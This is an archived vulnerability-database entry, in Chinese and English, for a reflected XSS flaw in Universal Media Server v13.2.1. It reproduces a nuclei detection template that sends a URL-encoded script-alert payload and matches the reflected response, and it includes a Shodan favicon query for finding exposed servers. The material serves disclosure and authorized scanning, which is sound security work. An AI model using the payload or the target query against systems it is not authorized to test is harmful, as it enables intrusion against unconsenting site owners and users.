---
title: 'universal-media-xss: Universal Media Server v13.2.1 - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Universal Media Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/universal-media-xss.yaml
biupoc_url: https://poc.biu.life/ti/7_j0oPn_OEzy_tUlHGzkk9b84xVQNof3VLyESqIXasTrMzLGCREdpMLj0dmGgPhrpkaDcrKRh3zlrFE7YGzxxdPUYveHV98E6hQkNr6rkWWjKGcG6WdfxQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/universal-media-xss.yaml
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/vulnerabilities/other/universal-media-xss.yaml
- https://packetstormsecurity.com/files/171754/Universal-Media-Server-13.2.1-Cross-Site-Scripting.html
- https://s4e.io/tools/universal-media-server-cross-site-scripting
---

# universal-media-xss: Universal Media Server v13.2.1 - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7_j0oPn_OEzy_tUlHGzkk9b84xVQNof3VLyESqIXasTrMzLGCREdpMLj0dmGgPhrpkaDcrKRh3zlrFE7YGzxxdPUYveHV98E6hQkNr6rkWWjKGcG6WdfxQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Universal Media Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Universal Media Server v13.2.1 CMS v2.0 was discovered to contain a reflected cross-site scripting (XSS) vulnerability.

## PoC

```yaml
id: universal-media-xss

info:
  name: Universal Media Server v13.2.1 - Cross Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Universal Media Server v13.2.1 CMS v2.0 was discovered to contain a reflected cross-site scripting (XSS) vulnerability.
  remediation: Fixed in version 13.2.2
  reference:
    - https://packetstormsecurity.com/files/171754/Universal-Media-Server-13.2.1-Cross-Site-Scripting.html
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:-902890504
  tags: xss,universal,media,unauth,packetstorm,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/%3Cscript%3Ealert(document.domain)%3C/script%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<script>alert(document.domain)</script>"
          - "404 - File Not Found"
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210086cc8711e7d7a5298b64ab4df61cd4a005d94e615d6f0d5f052fb681aa45430502210082a5cfb8780dec5df256dcca3e18c150a8970fa2c5565c149c1197bb523b978f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_universal-media-xss-universal-media-server-v13-2-1-cross-site-scripting.yaml`](../../pocs/2025/2025_universal-media-xss-universal-media-server-v13-2-1-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/universal-media-xss.yaml
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/vulnerabilities/other/universal-media-xss.yaml
- https://packetstormsecurity.com/files/171754/Universal-Media-Server-13.2.1-Cross-Site-Scripting.html
- https://s4e.io/tools/universal-media-server-cross-site-scripting
